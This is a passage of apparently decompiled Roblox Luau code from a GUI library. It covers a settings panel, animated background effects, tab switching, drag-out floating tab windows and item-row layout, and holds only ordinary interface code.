			v109(function()
				ImageLabel.ImageColor3 = t3.accent
			end)
			v35("TextLabel", {
				Size = UDim2.new(1, -18, 1, 0),
				Position = UDim2.fromOffset(18, 0),
				BackgroundTransparency = 1,
				Font = Enum.Font.BuilderSansBold,
				TextSize = 10,
				TextColor3 = t3.dim,
				TextXAlignment = Enum.TextXAlignment.Left,
				Text = string.upper(p88),
				ZIndex = 105
			}, Frame24)

			return Frame24
		end
		local function v436(p91, p92)
			local UIScale2 = v35("UIScale", {
				Scale = 0.82
			}, p91)

			task.delay(0.03 * p92, function()
				if UIScale2.Parent then
					v47(UIScale2, 0.24, {
						Scale = 1
					}, Enum.EasingStyle.Back)
				end
			end)
		end

		local Frame24

		local function v439()
			if not Frame24 then
				return
			end

			Frame20.Visible = false
			Frame24.Visible = true
		end
		local function v440()
			if not Frame24 or not Frame24.Visible then
				return
			end

			Frame24.Visible = false
			Frame20.Visible = true
		end
		local function v441()
			if Frame24 or not obj.AddTab then
				return
			end

			local v442 = obj:AddTab({
				Title = "Settings",
				Icon = "settings"
			})

			v442:AddSection("Appearance")
			v442:AddDropdown("__ui_theme", {
				Title = "Theme",
				Icon = "sun",
				Values = obj:GetThemes(),
				Default = v98.Theme or "Dark",
				Callback = function(p93)
					obj:SetTheme(p93)
				end
			})
			v442:AddColorPicker("__ui_accent", {
				Title = "Accent color",
				Icon = "pencil",
				Default = t3.accent,
				Callback = function(p94)
					obj:SetAccent(p94)
				end
			})
			v442:AddDropdown("__ui_effect", {
				Title = "Background effect",
				Icon = "bolt",
				Values = obj:GetAmbientVariants(),
				Default = Ambient,
				Callback = function(p95)
					obj:SetAmbient(p95)
				end
			})
			v442:AddSection("Controls")
			v442:AddKeybind("__ui_togglekey", {
				Title = "Toggle UI",
				Icon = "key",
				Default = ToggleKey,
				ChangedCallback = function(p96)
					ToggleKey = p96 or Enum.KeyCode.RightShift
				end
			})

			for i = #obj._tabs, 1, -1 do
				if obj._tabs[i] == v442 then
					table.remove(obj._tabs, i)

					break
				end
			end

			pcall(function()
				v442._btn:Destroy()
			end)
			Frame24 = v35("Frame", {
				Size = UDim2.new(1, 0, 1, 0),
				BackgroundTransparency = 1,
				Visible = false,
				ZIndex = 40
			}, Frame19)
			v442._page.Parent = Frame24
			v442._page.Size = UDim2.new(1, 0, 1, 0)
			v442._page.Position = UDim2.new(0, 0, 0, 0)
			pcall(function()
				v442._group:Destroy()
			end)

			local TextButton5 = v35("TextButton", {
				Size = UDim2.fromOffset(26, 26),
				AnchorPoint = Vector2.new(1, 0),
				Position = UDim2.new(1, -4, 0, 6),
				BackgroundColor3 = t3.accent2,
				BackgroundTransparency = 0.7,
				AutoButtonColor = false,
				Text = "×",
				Font = Enum.Font.BuilderSansExtraBold,
				TextSize = 16,
				TextColor3 = t3.dim,
				BorderSizePixel = 0,
				ZIndex = 43
			}, Frame24)

			v40(TextButton5, 8)
			v58(TextButton5, 0.9)
			table.insert(t8, TextButton5.MouseEnter:Connect(function()
				v47(TextButton5, 0.12, {
					BackgroundTransparency = 0.4,
					TextColor3 = t3.txt
				})
			end))
			table.insert(t8, TextButton5.MouseLeave:Connect(function()
				v47(TextButton5, 0.15, {
					BackgroundTransparency = 0.7,
					TextColor3 = t3.dim
				})
			end))
			table.insert(t8, TextButton5.MouseButton1Click:Connect(function()
				v440()
			end))
		end

		table.insert(t8, TextButton.MouseButton1Click:Connect(function()
			v441()

			if Frame24.Visible then
				v440()
			else
				v439()
			end
		end))

		local BorderFx = v98.BorderFx or "flow"
		local n13 = 0
		local u447
		local n14 = 0
		local n15 = 0.033333333333333333

		table.insert(t8, RunService.Heartbeat:Connect(function(i)
			if u404 then
				return
			end

			n14 += i

			if n14 < n15 then
				return
			end

			i = n14
			n14 = 0
			n13 += i

			if Ambient ~= "off" then
				if Ambient == "aurora" then
					t12[1].ImageColor3 = t3.accent
					t12[2].ImageColor3 = t3.accent2
					t12[1].Position = UDim2.new(0.5, math.floor(math.sin(n13 * 0.11) * v103 * 0.32), 0.42, math.floor(math.cos(n13 * 0.07) * v104 * 0.3))
					t12[2].Position = UDim2.new(0.5, math.floor(math.cos(n13 * 0.08) * v103 * 0.34), 0.55, math.floor(math.sin(n13 * 0.12) * v104 * 0.28))

					if t12[3] then
						t12[3].ImageColor3 = t3.accent:Lerp(t3.accent2, 0.5)
						t12[3].Position = UDim2.new(0.5, math.floor(math.sin(n13 * 0.05 + 2) * v103 * 0.26), 0.5, math.floor(math.cos(n13 * 0.06 + 1) * v104 * 0.34))
						t12[3].ImageTransparency = 0.93 + math.sin(n13 * 0.3) * 0.03
					end
				elseif Ambient == "tunnel" then
					for h, h in ipairs(t11) do
						h.prog = h.prog + i * 0.26

						if h.prog >= 1 then
							h.prog = h.prog - 1
						end

						local W = h.prog
						local A = math.floor(16 + W * (v103 * 1.5))

						h.img.Size = UDim2.fromOffset(A, A)
						h.stroke.Color = t3.accent

						local A = math.sin(W * math.pi)

						h.stroke.Transparency = 1 - A * 0.72 * (h.brightMul or 1)
						h.stroke.Thickness = (1 + (1 - W) * 2) * (h.thickMul or 1)
					end
				elseif Ambient == "water" then
					local h = #t11
					local W = v104 * 0.32
					local A = Frame2.AbsolutePosition
					local Q, s = 0, 0

					if u447 then
						Q = A.X - u447.X
						s = A.Y - u447.Y
					end

					u447 = A

					local _, _, _ = 30, 3.2, 9

					for F, F in ipairs(t11) do
						F.v = F.v - 30 * F.h * i
						F.v = F.v - Q * (F.u - 0.5) * 2.4
						F.v = F.v + s * 0.45
						F.v = F.v + math.sin(n13 * 1.7 + F.u * 9) * 5 * i
					end

					for F, A in ipairs(t11) do
						local Q = t11[F - 1] and t11[F - 1].h or A.h
						local s = t11[F + 1] and t11[F + 1].h or A.h

						A.v = A.v + (Q + s - 2 * A.h) * 9 * i
					end

					local F = math.clamp(3.2 * i, 0, 0.9)
					local A = t3.accent:Lerp(Color3.new(1, 1, 1), 0.55)

					for Q, Q in ipairs(t11) do
						Q.v = Q.v * (1 - F)
						Q.h = math.clamp(Q.h + Q.v * i, -W * 0.7, W * 1.3)
						Q.img.BackgroundColor3 = t3.accent
						Q.img.Size = UDim2.new(1 / h + 0.006, 0, 0, math.max(2, math.floor(W + Q.h)))

						if Q.foam then
							Q.foam.BackgroundColor3 = A
						end
					end
				elseif Ambient == "grid" then
					local h = t3.accent:Lerp(Color3.new(1, 1, 1), 0.4)

					for W, W in ipairs(t11) do
						if W.gridHorizon then
							W.img.BackgroundColor3 = h
						elseif W.gridGlow then
							W.img.BackgroundColor3 = t3.accent
							W.img.BackgroundTransparency = 0.86 - math.sin(n13 * 1.1) * 0.06
						else
							W.img.BackgroundColor3 = t3.accent
						end

						if W.gridH then
							W.prog = W.prog + i * 0.2

							if W.prog >= 1 then
								W.prog = W.prog - 1
							end

							local h = 0.5 + (W.prog * W.prog) * 0.5

							W.img.Position = UDim2.new(0, 0, h, 0)
							W.img.Size = UDim2.new(1, 0, 0, 1 + math.floor(W.prog * 2))
							W.img.BackgroundTransparency = 0.9 - math.sin(math.min(W.prog, 1) * math.pi) * 0.5
						end
					end
				elseif Ambient == "bubbles" then
					for h, h in ipairs(t11) do
						h.img.BackgroundColor3 = t3.accent
						h.y = h.y - h.sp * i

						if h.y < -h.r * 2 then
							h.x = math.random(10, v103 - 10)
							h.y = v104 + h.r * 2
							h.r = math.random(4, 12)
							h.sp = 18 + math.random() * 30
							h.img.Size = UDim2.fromOffset(h.r * 2, h.r * 2)
						end

						local W = math.sin(n13 * 1.2 + h.ph) * h.wob
						local F = 1 + math.sin(n13 * 2.6 + h.ph) * 0.06
						local A = math.max(2, math.floor(h.r * 2 * F))

						h.img.Size = UDim2.fromOffset(A, A)
						h.img.Position = UDim2.fromOffset(math.floor(h.x + W), math.floor(h.y))

						local W = 0.72

						if h.y < 50 then
							W = 0.72 + (1 - h.y / 50) * 0.28
						end

						h.img.BackgroundTransparency = math.clamp(W, 0, 1)
					end
				else
					for h, h in ipairs(t11) do
						if h.static then
							h.img.BackgroundColor3 = t3.accent
						elseif Ambient == "stars" then
							h.img.ImageColor3 = t3.accent

							local W = 0.35 + 0.5 * (0.5 + 0.5 * math.sin(n13 * h.tw + h.ph))

							h.img.ImageTransparency = W
							h.img.Position = UDim2.fromOffset(math.floor(h.x), math.floor(h.y))
						else
							h.img.ImageColor3 = t3.accent
							h.y -= h.sp * i

							if (h.sp > 0 and h.y < -20.0) or (h.sp < 0 and h.y > v104 + 20) then
								v128(h)
							end

							local i = 0

							if h.y > v104 - 40 then
								i = (h.y - (v104 - 40)) / 48
							elseif h.y < 40 then
								i = (40 - h.y) / 48
							end

							local W = (Ambient ~= "rain") and math.sin(n13 * 1.6 + h.ph) * 0.06 or 0

							h.img.ImageTransparency = math.clamp(h.tr + W + math.max(i, 0) * (1 - h.tr), 0, 1)

							local i = (h.sw > 0) and math.sin(n13 * 0.8 + h.ph) * h.sw or 0

							h.img.Position = UDim2.fromOffset(math.floor(h.x + i), math.floor(h.y))
						end
					end
				end
			end

			if BorderFx == "off" then
				return
			end

			UIGradient2.Rotation = (n13 * 45) % 360

			if BorderFx == "rgb" then
				local i = (n13 * 0.12) % 1

				UIGradient2.Color = ColorSequence.new(Color3.fromHSV(i, 0.8, 1), Color3.fromHSV((i + 0.15) % 1, 0.8, 1))
			else
				local i, h, D = t3.accent:ToHSV()
				local W = math.sin(n13 * 1.5) * 0.05

				UIGradient2.Color = ColorSequence.new(Color3.fromHSV((i + W) % 1, h, D), Color3.fromHSV((i - 0.06 + W) % 1, math.min(h + 0.15, 1), D * 0.8))
			end
		end))
		obj.SetBorderFx = function(p97, p98)
			BorderFx = p98 or "flow"

			if BorderFx == "off" then
				UIGradient2.Rotation = 90
				UIGradient2.Color = ColorSequence.new(t3.accent, t3.accent2)
			end
		end
		obj.SetAmbient = function(p99, p100)
			if p100 == false then
				Ambient = "off"
			elseif p100 == "off" then
				Ambient = "off"
				v132()

				return
			elseif type(p100) == "string" then
				Ambient = p100
			else
				Ambient = "particles"
			end

			v132()
		end
		obj.GetAmbientVariants = function()
			local t27 = { "off" }

			for _, v in ipairs(t10) do
				table.insert(t27, v)
			end

			return t27
		end

		local function v497(p101)
			if Frame24 and Frame24.Visible then
				v440()
			end

			if obj._activeTab == p101 then
				return
			end

			local _activeTab = obj._activeTab
			local _index = _activeTab and _activeTab._index or 0

			obj._activeTab = p101

			local _index2 = p101._index or 0

			TextBox.PlaceholderText = "Search all tabs..."

			for _, tab in ipairs(obj._tabs) do
				local enabled = tab == p101

				tab._grad.Enabled = enabled
				v47(tab._btn, 0.15, {
					BackgroundTransparency = enabled and 0 or 1
				})

				if tab._btnStroke then
					v47(tab._btnStroke, 0.2, {
						Transparency = enabled and 0.3 or 1
					})
				end

				if tab._iconScale then
					if enabled then
						tab._iconScale.Scale = 1.18
						v47(tab._iconScale, 0.3, {
							Scale = 1
						}, Enum.EasingStyle.Back)
					else
						v47(tab._iconScale, 0.15, {
							Scale = 1
						})
					end
				end

				if tab._iconImg then
					v47(tab._iconImg, 0.15, {
						ImageColor3 = enabled and Color3.new(1, 1, 1) or t3.dim
					})
				end

				if tab._iconTxt then
					v47(tab._iconTxt, 0.15, {
						TextColor3 = enabled and Color3.new(1, 1, 1) or t3.dim
					})
				end
			end

			v47(Frame20, math.clamp(0.28 + math.max(0, math.abs(_index2 - _index) - 1) * 0.07, 0.28, 0.55), {
				Position = UDim2.new(0, 0, -_index2, 0)
			}, Enum.EasingStyle.Quint)
			v411()
		end

		obj.AddTab = function(p102, p103)
			local v504 = p103 or {}
			local t28 = {
				_items = {}
			}
			local TextButton5 = v35("TextButton", {
				Size = UDim2.fromOffset(42, 42),
				BackgroundColor3 = t3.accent2,
				BackgroundTransparency = 1,
				AutoButtonColor = false,
				Text = "",
				BorderSizePixel = 0,
				ZIndex = 3
			}, ScrollingFrame)

			v40(TextButton5, 11)
			t28._grad = v35("UIGradient", {
				Rotation = 90,
				Enabled = false,
				Color = ColorSequence.new(t3.accent, t3.accent2),
				Transparency = NumberSequence.new(0.5, 0.74)
			}, TextButton5)
			t28._title = v504.Title
			v51(TextButton5, 11)
			v58(TextButton5, 0.9)

			local Icon = v504.Icon and v29(v504.Icon) or nil

			if Icon then
				t28._iconImg = v35("ImageLabel", {
					Size = UDim2.fromOffset(20, 20),
					AnchorPoint = Vector2.new(0.5, 0.5),
					Position = UDim2.new(0.5, 0, 0.5, 0),
					BackgroundTransparency = 1,
					Image = Icon,
					ImageColor3 = t3.dim,
					ZIndex = 4
				}, TextButton5)
			else
				local v508 = v35
				local s6 = "TextLabel"

				t28._iconTxt = v508(s6, {
					Size = UDim2.new(1, 0, 1, 0),
					AnchorPoint = Vector2.new(0.5, 0.5),
					Position = UDim2.new(0.5, 0, 0.5, 0),
					BackgroundTransparency = 1,
					Font = Enum.Font.BuilderSansBold,
					TextSize = 15,
					TextColor3 = t3.dim,
					Text = string.upper(string.sub(v504.Title or "?", 1, 1)),
					ZIndex = 4
				}, TextButton5)
			end

			t28._btn = TextButton5
			t28._btnStroke = v41(TextButton5, t3.accent, 1, 1.5)
			t28._iconScale = v35("UIScale", {
				Scale = 1
			}, t28._iconImg or t28._iconTxt)
			v109(function()
				t28._grad.Color = ColorSequence.new(t3.accent, t3.accent2)
				TextButton5.BackgroundColor3 = t3.accent2

				local v510 = obj._activeTab == t28

				if t28._iconImg then
					t28._iconImg.ImageColor3 = v510 and Color3.new(1, 1, 1) or t3.dim
				elseif t28._iconTxt then
					t28._iconTxt.TextColor3 = v510 and Color3.new(1, 1, 1) or t3.dim
				end

				t28._btnStroke.Color = t3.accent
				t28._btnStroke.Transparency = v510 and 0.3 or 1
			end)

			local function v511()
				v236(TextButton5, v504.Title or "Tab")

				if obj._activeTab ~= t28 then
					v47(TextButton5, 0.15, {
						BackgroundTransparency = 0.75
					})
					v47(t28._btnStroke, 0.15, {
						Transparency = 0.6
					})
					v47(t28._iconScale, 0.15, {
						Scale = 1.08
					})

					if t28._iconImg then
						v47(t28._iconImg, 0.15, {
							ImageColor3 = t3.txt
						})
					elseif t28._iconTxt then
						v47(t28._iconTxt, 0.15, {
							TextColor3 = t3.txt
						})
					end
				end
			end

			table.insert(t8, TextButton5.MouseEnter:Connect(v511))
			table.insert(t8, TextButton5.MouseLeave:Connect(function()
				v237()

				if obj._activeTab ~= t28 then
					v47(TextButton5, 0.15, {
						BackgroundTransparency = 1
					})
					v47(t28._btnStroke, 0.15, {
						Transparency = 1
					})
					v47(t28._iconScale, 0.15, {
						Scale = 1
					})

					if t28._iconImg then
						v47(t28._iconImg, 0.15, {
							ImageColor3 = t3.dim
						})
					elseif t28._iconTxt then
						v47(t28._iconTxt, 0.15, {
							TextColor3 = t3.dim
						})
					end
				end
			end))

			local Frame25 = Instance.new("Frame")

			t28._index = #obj._tabs
			Frame25.Size = UDim2.new(1, 0, 1, 0)
			Frame25.Position = UDim2.new(0, 0, t28._index, 0)
			Frame25.BackgroundTransparency = 1
			Frame25.BorderSizePixel = 0
			Frame25.Visible = true
			Frame25.Parent = Frame20
			t28._group = Frame25

			local ScrollingFrame2 = v35("ScrollingFrame", {
				Size = UDim2.new(1, 0, 1, 0),
				BackgroundTransparency = 1,
				BorderSizePixel = 0,
				ScrollBarThickness = 2,
				ScrollBarImageColor3 = t3.accent2,
				ScrollBarImageTransparency = 1,
				CanvasSize = UDim2.new(),
				AutomaticCanvasSize = Enum.AutomaticSize.Y,
				ScrollingDirection = Enum.ScrollingDirection.Y
			}, Frame25)

			table.insert(t8, ScrollingFrame2.MouseEnter:Connect(function()
				v47(ScrollingFrame2, 0.15, {
					ScrollBarImageTransparency = 0.4
				})
			end))
			table.insert(t8, ScrollingFrame2.MouseLeave:Connect(function()
				v47(ScrollingFrame2, 0.3, {
					ScrollBarImageTransparency = 1
				})
			end))
			v35("UIListLayout", {
				Padding = UDim.new(0, 6),
				SortOrder = Enum.SortOrder.LayoutOrder
			}, ScrollingFrame2)
			v42(ScrollingFrame2, 12, 12, 12, 12)
			t28._page = ScrollingFrame2
			v110(ScrollingFrame2, "ScrollBarImageColor3", "accent2")

			local Frame26 = v35("Frame", {
				Size = UDim2.new(1, 0, 0, v504.Description and 48 or 30),
				BackgroundTransparency = 1,
				LayoutOrder = -1
			}, ScrollingFrame2)

			v110(v35("TextLabel", {
				Size = UDim2.new(1, 0, 0, 26),
				BackgroundTransparency = 1,
				Font = Enum.Font.BuilderSansExtraBold,
				TextSize = 20,
				TextColor3 = t3.txt,
				TextXAlignment = Enum.TextXAlignment.Left,
				Text = v504.Title or "Tab"
			}, Frame26), "TextColor3", "txt")

			if v504.Description then
				v110(v35("TextLabel", {
					Size = UDim2.new(1, 0, 0, 15),
					Position = UDim2.fromOffset(0, 30),
					BackgroundTransparency = 1,
					Font = Enum.Font.BuilderSansMedium,
					TextSize = 12,
					TextColor3 = t3.dim,
					TextXAlignment = Enum.TextXAlignment.Left,
					TextTruncate = Enum.TextTruncate.AtEnd,
					Text = v504.Description
				}, Frame26), "TextColor3", "dim")
			end

			table.insert(obj._tabs, t28)

			local v515

			t28.Select = function()
				if t28._floating then
					v515()

					return
				end

				v497(t28)
			end

			local function v516(p104)
				if t28._iconImg then
					t28._iconImg.ImageTransparency = p104 and 0.72 or 0
				elseif t28._iconTxt then
					t28._iconTxt.TextTransparency = p104 and 0.72 or 0
				end
			end
			local function v517(p105)
				if t28._floating then
					return
				end

				local ViewportSize2 = Workspace.CurrentCamera and Workspace.CurrentCamera.ViewportSize

				ViewportSize2 = ViewportSize2 or Vector2.new(1280, 720)

				local Frame27 = v35("Frame", {
					Size = UDim2.fromOffset(320, 400),
					Position = UDim2.fromOffset(math.clamp(math.floor(p105.X - 160), 0, math.max(0, math.floor(ViewportSize2.X - 320))), math.clamp(math.floor(p105.Y - 17), 0, math.max(0, math.floor(ViewportSize2.Y - 60)))),
					BackgroundTransparency = 1,
					Active = true,
					ZIndex = 20
				}, Frame22)

				v35("ImageLabel", {
					Image = "rbxassetid://6015897843",
					ScaleType = Enum.ScaleType.Slice,
					SliceCenter = Rect.new(49, 49, 450, 450),
					ImageColor3 = Color3.new(0, 0, 0),
					ImageTransparency = 0.55,
					BackgroundTransparency = 1,
					Size = UDim2.new(1, 36, 1, 36),
					AnchorPoint = Vector2.new(0.5, 0.5),
					Position = UDim2.new(0.5, 0, 0.5, 6),
					ZIndex = 19
				}, Frame27)

				local Frame28 = v35("Frame", {
					Size = UDim2.new(1, 0, 1, 0),
					BackgroundColor3 = Color3.new(1, 1, 1),
					BackgroundTransparency = t3.winTr,
					BorderSizePixel = 0,
					ClipsDescendants = true,
					ZIndex = 20
				}, Frame27)

				v40(Frame28, 12)

				local UIGradient5 = v35("UIGradient", {
					Rotation = 90,
					Color = ColorSequence.new({
						ColorSequenceKeypoint.new(0, t3.panelTop),
						ColorSequenceKeypoint.new(math.clamp(0.085, 0.01, 0.99), t3.panel),
						ColorSequenceKeypoint.new(1, t3.panel)
					})
				}, Frame28)
				local v522 = v41(Frame28, t3.accent, t3.bAccent, 1)

				v109(function()
					v522.Color = t3.accent
					UIGradient5.Color = ColorSequence.new({
						ColorSequenceKeypoint.new(0, t3.panelTop),
						ColorSequenceKeypoint.new(math.clamp(0.085, 0.01, 0.99), t3.panel),
						ColorSequenceKeypoint.new(1, t3.panel)
					})
				end)

				local TextButton6 = v35("TextButton", {
					Size = UDim2.new(1, 0, 0, 34),
					BackgroundTransparency = 1,
					Text = "",
					AutoButtonColor = false,
					ZIndex = 21
				}, Frame28)
				local n16 = 12

				if Icon then
					v35("ImageLabel", {
						Size = UDim2.fromOffset(16, 16),
						Position = UDim2.fromOffset(12, 9),
						BackgroundTransparency = 1,
						Image = Icon,
						ImageColor3 = t3.accent,
						ZIndex = 22
					}, TextButton6)
					n16 = 34
				end

				v35("TextLabel", {
					Size = UDim2.new(1, -n16 - 40, 1, 0),
					Position = UDim2.fromOffset(n16, 0),
					BackgroundTransparency = 1,
					Font = Enum.Font.BuilderSansBold,
					TextSize = 13,
					TextColor3 = t3.txt,
					TextXAlignment = Enum.TextXAlignment.Left,
					Text = v504.Title or "Tab",
					ZIndex = 22
				}, TextButton6)

				local TextButton7 = v35("TextButton", {
					Size = UDim2.fromOffset(24, 24),
					Position = UDim2.new(1, -30, 0, 5),
					BackgroundColor3 = t3.accent2,
					BackgroundTransparency = 1,
					AutoButtonColor = false,
					Text = "",
					BorderSizePixel = 0,
					ZIndex = 22
				}, TextButton6)

				v40(TextButton7, 12)

				local Frame29 = v35("Frame", {
					Size = UDim2.fromOffset(9, 9),
					Position = UDim2.fromOffset(8, 8),
					BackgroundTransparency = 1,
					ZIndex = 23
				}, TextButton7)

				v41(Frame29, t3.dim, 0.2, 1.4)
				v40(Frame29, 2)
				TextButton7.MouseEnter:Connect(function()
					v47(TextButton7, 0.12, {
						BackgroundTransparency = 0.6
					})
				end)
				TextButton7.MouseLeave:Connect(function()
					v47(TextButton7, 0.15, {
						BackgroundTransparency = 1
					})
				end)
				t28._group.Parent = Frame28
				t28._group.Size = UDim2.new(1, 0, 1, -34)
				t28._group.Position = UDim2.fromOffset(0, 34)
				t28._group.Visible = true

				if t28._group:IsA("CanvasGroup") then
					t28._group.GroupTransparency = 0
				end

				t28._floating = Frame27
				v516(true)

				if obj._activeTab == t28 then
					obj._activeTab = nil

					for _, tab in ipairs(obj._tabs) do
						if not (tab == t28 or tab._floating) then
							v497(tab)

							break
						end
					end

					t28._group.Visible = true

					if t28._group:IsA("CanvasGroup") then
						t28._group.GroupTransparency = 0
					end
				end

				v47(v35("UIScale", {
					Scale = 0.85
				}, Frame27), 0.25, {
					Scale = 1
				}, Enum.EasingStyle.Back)
				v84(TextButton6, Frame27, t8, true)

				local u529 = false

				table.insert(t8, TextButton6.InputBegan:Connect(function(input)
					if input.UserInputType == Enum.UserInputType.MouseButton1 then
						u529 = true
					elseif input.UserInputType == Enum.UserInputType.Touch then
						u529 = true

						return
					end
				end))
				table.insert(t8, UserInputService.InputEnded:Connect(function(input)
					if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then
						return
					end

					if not u529 then
						return
					end

					u529 = false

					if not t28._floating then
						return
					end

					local v530 = Frame27.AbsolutePosition + Frame27.AbsoluteSize / 2
					local AbsolutePosition = Frame.AbsolutePosition
					local AbsoluteSize = Frame.AbsoluteSize

					if Frame.Visible and AbsolutePosition.X <= v530.X and v530.X <= AbsolutePosition.X + AbsoluteSize.X and AbsolutePosition.Y <= v530.Y and v530.Y <= AbsolutePosition.Y + AbsoluteSize.Y then
						v515()
					end
				end))
				TextButton7.MouseButton1Click:Connect(function()
					v515()
				end)
			end

			v515 = function()
				local _floating = t28._floating

				if not _floating then
					return
				end

				t28._floating = nil
				t28._group.Parent = Frame20
				t28._group.Size = UDim2.new(1, 0, 1, 0)
				t28._group.Position = UDim2.new(0, 0, t28._index, 0)
				t28._group.Visible = true

				if t28._group:IsA("CanvasGroup") then
					t28._group.GroupTransparency = 0
				end

				v516(false)
				v497(t28)

				local UIScale2 = _floating:FindFirstChildOfClass("UIScale")

				if UIScale2 then
					v47(UIScale2, 0.2, {
						Scale = 0
					}, Enum.EasingStyle.Quart, Enum.EasingDirection.In)
					task.delay(0.22, function()
						pcall(function()
							_floating:Destroy()
						end)
					end)
				else
					pcall(function()
						_floating:Destroy()
					end)
				end
			end

			local u535 = false
			local u536 = false
			local u537 = false
			local vector2 = Vector2.zero
			local Frame27
			local n17 = 0
			local u541 = false

			table.insert(t8, TextButton5.InputBegan:Connect(function(input)
				if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then
					return
				end

				if t28._floating then
					return
				end

				u535 = true
				u536 = false
				u541 = input.UserInputType == Enum.UserInputType.Touch
				n17 = os.clock()
				vector2 = Vector2.new(input.Position.X, input.Position.Y)
			end))
			table.insert(t8, UserInputService.InputChanged:Connect(function(input)
				if not u535 then
					return
				end

				if input.UserInputType ~= Enum.UserInputType.MouseMovement and input.UserInputType ~= Enum.UserInputType.Touch then
					return
				end

				local vector22 = Vector2.new(input.Position.X, input.Position.Y)
				local v543 = u541 and 26 or 12

				if u541 and not u536 and os.clock() - n17 < 0.4 then
					if v543 < (vector22 - vector2).Magnitude then
						u535 = false
					end

					return
				end

				if not u536 and v543 < (vector22 - vector2).Magnitude then
					u536 = true
					Frame27 = v35("Frame", {
						Size = UDim2.fromOffset(42, 42),
						BackgroundColor3 = t3.accent2,
						BackgroundTransparency = 0.45,
						BorderSizePixel = 0,
						ZIndex = 200
					}, ScreenGui)
					v40(Frame27, 11)
					v41(Frame27, t3.accent, 0.35, 1.2)

					if Icon then
						v35("ImageLabel", {
							Size = UDim2.fromOffset(20, 20),
							Position = UDim2.fromOffset(11, 11),
							BackgroundTransparency = 1,
							Image = Icon,
							ImageColor3 = Color3.new(1, 1, 1),
							ZIndex = 201
						}, Frame27)
					else
						v35("TextLabel", {
							Size = UDim2.new(1, 0, 1, 0),
							BackgroundTransparency = 1,
							Font = Enum.Font.BuilderSansBold,
							TextSize = 15,
							TextColor3 = Color3.new(1, 1, 1),
							Text = string.upper(string.sub(v504.Title or "?", 1, 1)),
							ZIndex = 201
						}, Frame27)
					end
				end

				if u536 and Frame27 then
					Frame27.Position = UDim2.fromOffset(math.floor(vector22.X - 21), math.floor(vector22.Y - 21))
				end
			end))
			table.insert(t8, UserInputService.InputEnded:Connect(function(input)
				if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then
					return
				end

				if not u535 then
					return
				end

				u535 = false

				if not u536 then
					return
				end

				u537 = true

				local vector22 = Vector2.new(input.Position.X, input.Position.Y)

				if Frame27 then
					pcall(function()
						Frame27:Destroy()
					end)
					Frame27 = nil
				end

				local AbsolutePosition = Frame.AbsolutePosition
				local AbsoluteSize = Frame.AbsoluteSize

				if not (vector22.X >= AbsolutePosition.X and vector22.X <= AbsolutePosition.X + AbsoluteSize.X and vector22.Y >= AbsolutePosition.Y and vector22.Y <= AbsolutePosition.Y + AbsoluteSize.Y) then
					v517(vector22)
				end
			end))
			table.insert(t8, TextButton5.MouseButton1Click:Connect(function()
				if u537 then
					u537 = false

					return
				end

				t28.Select()
			end))

			if #obj._tabs == 1 then
				task.defer(function()
					v497(t28)
				end)
			end

			local function v547(p106, p107)
				table.insert(t28._items, {
					frame = p106,
					text = p107 or ""
				})
			end
			local function v548(p108, p109, p110)
				local v549 = p108.Description ~= nil
				local v550 = (v549 and 54 or 42) + (p110 or 0)
				local Frame28 = v35("Frame", {
					Size = UDim2.new(1, 0, 0, v550),
					BackgroundColor3 = t3.row,
					BackgroundTransparency = t3.cardTr,
					BorderSizePixel = 0
				}, ScrollingFrame2)

				v40(Frame28, 11)
				v110(Frame28, "BackgroundColor3", "row")

				local v552 = v41(Frame28, t3.line, 1, 1)

				v110(v552, "Color", "line")

				local n18 = 13
				local v554 = v549 and 11

				if not v554 then
					v554 = (v550 - (p110 or 0)) / 2 - 9
				end

				local Icon2 = p108.Icon and v29(p108.Icon) or nil

				if Icon2 then
					local v556 = v35
					local s7 = "Frame"
					local t29 = {
						Size = UDim2.fromOffset(26, 26),
						Position = UDim2.fromOffset(12, v554 + (v549 and 5 or -4))
					}

					t29.BackgroundColor3 = t3.inputBg
					t29.BackgroundTransparency = 0.35
					t29.BorderSizePixel = 0

					local v559 = v556(s7, t29, Frame28)

					v40(v559, 8)
					v110(v559, "BackgroundColor3", "inputBg")

					local ImageLabel = v35("ImageLabel", {
						Size = UDim2.fromOffset(16, 16),
						Position = UDim2.fromOffset(5, 5),
						BackgroundTransparency = 1,
						Image = Icon2,
						ImageColor3 = t3.accent
					}, v559)

					v109(function()
						ImageLabel.ImageColor3 = t3.accent
					end)
					n18 = 47
				end

				local TextLabel7 = v35("TextLabel", {
					Size = UDim2.new(1, -(p109 or 70) - 15 - n18, 0, 18),
					Position = UDim2.fromOffset(n18, v554),
					BackgroundTransparency = 1,
					Font = Enum.Font.BuilderSansBold,
					TextSize = 14,
					TextColor3 = t3.txt,
					TextXAlignment = Enum.TextXAlignment.Left,
					TextTruncate = Enum.TextTruncate.AtEnd,
					Text = p108.Title or ""
				}, Frame28)

				v110(TextLabel7, "TextColor3", "txt")

				if p108.Tag and tostring(p108.Tag) ~= "" then
					local Frame29 = v35("Frame", {
						Size = UDim2.fromOffset(0, 16),
						AutomaticSize = Enum.AutomaticSize.X,
						BackgroundColor3 = t3.accent2,
						BackgroundTransparency = 0.1,
						BorderSizePixel = 0,
						Position = UDim2.fromOffset(n18, v554 + 1),
						ZIndex = 3
					}, Frame28)

					v40(Frame29, 8)
					v110(Frame29, "BackgroundColor3", "accent2")

					local v563 = v41(Frame29, t3.accent, 0.4, 1)
					local TextLabel8 = v35("TextLabel", {
						Size = UDim2.new(0, 0, 1, 0),
						AutomaticSize = Enum.AutomaticSize.X,
						BackgroundTransparency = 1,
						Font = Enum.Font.BuilderSansBold,
						TextSize = 10,
						TextColor3 = t3.accent,
						Text = "  " .. string.upper(tostring(p108.Tag)) .. "  ",
						ZIndex = 4
					}, Frame29)

					v109(function()
						v563.Color = t3.accent
						TextLabel8.TextColor3 = t3.accent
						Frame29.BackgroundColor3 = t3.accent2
					end)

					local function v565()
						local X = TextLabel7.TextBounds.X

						if X <= 0 then
							X = 96
						end

						local X2 = Frame28.AbsoluteSize.X > 0 and Frame28.AbsoluteSize.X or 300
						local v568 = X2 - (p109 or 70) - 12 - (Frame29.AbsoluteSize.X > 0 and Frame29.AbsoluteSize.X or 44)
						local v569 = v554 + 1

						Frame29.Position = UDim2.fromOffset(math.max(n18, math.min(n18 + X + 8, v568)), v569)
					end

					v565()
					task.defer(v565)
